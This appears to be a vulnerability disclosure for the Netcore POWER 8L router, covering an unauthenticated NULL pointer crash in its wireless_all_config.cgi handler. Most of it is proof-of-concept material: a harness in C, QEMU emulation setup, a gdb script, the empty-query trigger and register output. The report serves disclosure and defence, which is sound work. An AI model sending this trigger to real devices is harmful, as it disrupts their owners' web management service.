# Netcore POWER 8L

- Vendor: Netcore
- Product: POWER 8L
- Firmware Version: V3.0.8.904
- Vulnerability Type: Unauthenticated NULL Pointer Dereference DoS (CWE-476)

## Overview

`wireless_all_config.cgi` is a session-exempt (`perm=255`) action dispatched by `/cgi-bin/cgitest.cgi`. An empty query causes `get_form_value("action")` to return NULL; the handler fails to validate the result and reaches `strcmp(NULL, "get")` near `0x432530`, causing a SIGSEGV in libc `strcmp`. A remote unauthenticated attacker can crash the current CGI child process with a single request.

Reproduction command (QEMU user-mode harness, **not HTTP**):

`CUR_USER_PERM=1 /usr/bin/timeout 8 chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/wireless_all_config.cgi ''`

The request notation preserved in the source report is `GET /cgi-bin/cgitest.cgi  (action=wireless_all_config.cgi)  with no parameters`; the action is supplied as `argv[0]` (one `cgitest.cgi` copy per action masquerading as `argv[0]`), not as an extra `action=` URL parameter.

## Vulnerability Details

`wireless_all_config.cgi` is a session-exempt (`perm=255`) action. Trigger chain:

1. An empty query causes `get_form_value("action")` to return `NULL`.
2. The handler does not validate the result.
3. It reaches `strcmp(NULL, "get")` near `0x432530`.
4. libc `strcmp` reads address 0 and faults.

```
handler     0x004324dc  (wireless_all_config.cgi)
strcmp call 0x00432530  -> strcmp(NULL, "get")
faulting pc 0x3fc55d30  (libc strcmp: lbu v1,0(a0)), a0=0x0
```

gdb places the fault at `pc=0x3fc55d30` in libc `strcmp` (`lbu v1,0(a0)`), with `a0=0x0` consistent with the null-pointer conclusion. This is CWE-476, not a buffer overflow, and there is no PC-control evidence. Handler address: `0x004324dc`.

**Key pitfalls**: ① the action is passed as `argv[0]` via one physical `cgitest.cgi` copy per action — do not turn it into an `action=` URL parameter; ② the CGI writes its response over fd 31, so a plain chroot+exec shows no response and you must use the `launcher31` harness; ③ `$ROOT/var/tmp/p8lh` (host) and `/tmp/p8lh` (inside chroot) must be the same mapped directory — do not change the paths; ④ `perm=255` means no login session is needed, and `CUR_USER_PERM=1` reproduces that state; ⑤ `data err` or a normal parameter error is NOT this crash — the verdict requires a SIGSEGV with gdb landing in libc `strcmp`.

## Proof of Concept

Everything needed is below. The harness source, environment setup, gdb helper and attack commands are all reproduced; no external file is required.

### Environment setup (self-contained)

Only operate in a local authorised environment (original lab host `192.168.35.137`, user `iotsec-zone` / `iot`). The gdb evidence came from a QEMU user-mode harness: the rootfs is the FirmAE scratch/5 image mounted at `/tmp/p8lmnt` (already carrying the prior switch-side `nc_uiname2if` null-check patch). The command form is `chroot /tmp/p8lmnt /qemu-mipsel-static /launcher31 /tmp/p8lh/<action>.cgi '<query>'`.

`launcher31` is the harness that runs a CGI with its response fd on fd 31 and echoes it to stdout. Its original binary is not preserved, but its behaviour (`pipe` → `dup2(fd31)` → `execv`) is fully reproducible with this equivalent C source:

```c
/* launcher31.c - minimal CGI harness: run a CGI with its response fd on fd 31.
 * Equivalent reconstruction of the observed harness behaviour:
 * create a pipe, map the child's fd 31 to the pipe write end, execv the CGI,
 * and echo whatever the CGI writes to fd 31 on stdout.
 * Compile: gcc -O2 -o launcher31 launcher31.c
 * Install the resulting binary as /launcher31 inside the rootfs.
 */
#include <unistd.h>
#include <stdlib.h>
#include <stdio.h>
#include <sys/wait.h>

int main(int argc, char **argv) {
    int p[2];
    if (argc < 2) { fprintf(stderr, "usage: %s <cgi> [query]\n", argv[0]); return 2; }
    if (pipe(p)) { perror("pipe"); return 2; }
    pid_t pid = fork();
    if (pid == 0) {
        close(p[0]);
        if (dup2(p[1], 31) < 0) { perror("dup2"); _exit(127); }
        close(p[1]);
        char *cargv[] = { argv[1], (argc > 2 ? argv[2] : NULL), NULL };
        execv(argv[1], cargv);
        perror("execv"); _exit(127);
    }
    close(p[1]);
    char buf[8192]; ssize_t n;
    while ((n = read(p[0], buf, sizeof buf)) > 0) fwrite(buf, 1, n, stdout);
    close(p[0]);
    int st; waitpid(pid, &st, 0);
    return 0;
}
```

```bash
# compile and install the harness
gcc -O2 -o launcher31 launcher31.c
cp launcher31 /tmp/p8lmnt/launcher31

# rootfs / action-copy setup
ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
mkdir -p "$H"
[ -f "$H/wireless_all_config.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/wireless_all_config.cgi"
```

If the full Web stack is needed instead, the system-level startup command recorded in the source material is:

```bash
sudo qemu-system-mipsel -m 384 -M malta -name p8l \
  -kernel /home/iotsec-zone/Tools/FirmAE/binaries/vmlinux.mipsel.4 \
  -drive if=ide,format=raw,file=/home/iotsec-zone/Tools/FirmAE/scratch/5/image.raw \
  -append "root=/dev/sda1 console=ttyS0 nandsim.parts=64,64,64,64,64,64,64,64,64,64 rdinit=/firmadyne/preInit.sh rw debug ignore_loglevel print-fatal-signals=1 FIRMAE_NET=true FIRMAE_NVRAM=true FIRMAE_KERNEL=true FIRMAE_ETC=true user_debug=0 firmadyne.syscall=1" \
  -serial file:/var/tmp/p8l.serial.log -serial unix:/tmp/qemu.p8l.S1,server,nowait \
  -monitor unix:/tmp/qemu.p8l,server,nowait -display none \
  -device e1000,netdev=net0 -netdev tap,id=net0,ifname=tap5_0,script=no -daemonize
# guest: tap5_0=192.168.0.2/24, br0=192.168.0.1
ip link set eth0 up
brctl addif br0 eth0
/firmadyne/busybox setsid /bin/boa -p /web -f /etc/boa.conf </dev/null >/tmp/boa.out 2>&1 &
```

### Helper script — `gdb_run.sh` (full source)

```bash
#!/bin/bash
# start qemu gdbstub for a given action+query (args: action query port)
ROOT=/tmp/p8lmnt
pkill -f 'qemu-mipsel-static -g' 2>/dev/null
sleep 1
nohup env CUR_USER_PERM=1 chroot $ROOT /qemu-mipsel-static -g "${3:-1234}" "/tmp/p8lh/$1" "$2" > /dev/null 2>&1 &
sleep 2
echo started
```

### Step 1 — trigger the empty-query crash

```bash
ROOT=/tmp/p8lmnt
H=$ROOT/var/tmp/p8lh
[ -f "$H/wireless_all_config.cgi" ] || cp -f $ROOT/web/cgi-bin/cgitest.cgi "$H/wireless_all_config.cgi"
CUR_USER_PERM=1 /usr/bin/timeout 8 chroot $ROOT /qemu-mipsel-static /launcher31 /tmp/p8lh/wireless_all_config.cgi ''
```

Expected: the current CGI child process crashes and the connection is reset (`run_fuzz.sh` detects `uncaught target signal`; dedicated scripts detect `signal 11`).

### Step 2 — confirm the fault site with gdb

```bash
bash gdb_run.sh wireless_all_config.cgi '' 1234
# then in gdb: target remote :1234 ; continue ; info registers
```

```text
wireless_all_config.cgi:      pc=0x3fc55d30, ra=0x432534, a0=0x0, a1=0x476860("get")
```

Expected: faulting PC `0x3fc55d30` in libc `strcmp`, return address `0x432534` matching the handler call site `0x432530`, comparison operands `a0=0x0` and `a1=0x476860("get")`.

## Impact

An unauthenticated attacker can repeatedly crash CGI child processes, causing limited denial of service. Boa forks per request; the evidence does not show a crash of the main boa service, controlled PC, command execution, or information disclosure. The source report characterizes the practical impact as low-impact DoS. CVSS 3.1 vector `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L`, suggested score **5.3 (Medium)** (`A:L` reflects the confirmed CGI child-process crash; an unproven main-service outage is not counted).

## Reproduction Result

Dynamic QEMU user-mode reproduction with gdb register evidence:

```
wireless_all_config.cgi:      pc=0x3fc55d30, ra=0x432534, a0=0x0, a1=0x476860("get")
```

- Faulting PC: `0x3fc55d30` in libc `strcmp`.
- Call site: `0x432530`; return address: `0x432534`.
- Comparison operands: `a0=0x0`, `a1=0x476860("get")`.
- Impact boundary: current CGI child-process DoS, not extended to main-service crash or RCE.
- No complete HTTP response body was preserved in the source; none is invented here. Only local authorised emulation was used; no real device or online service was contacted.
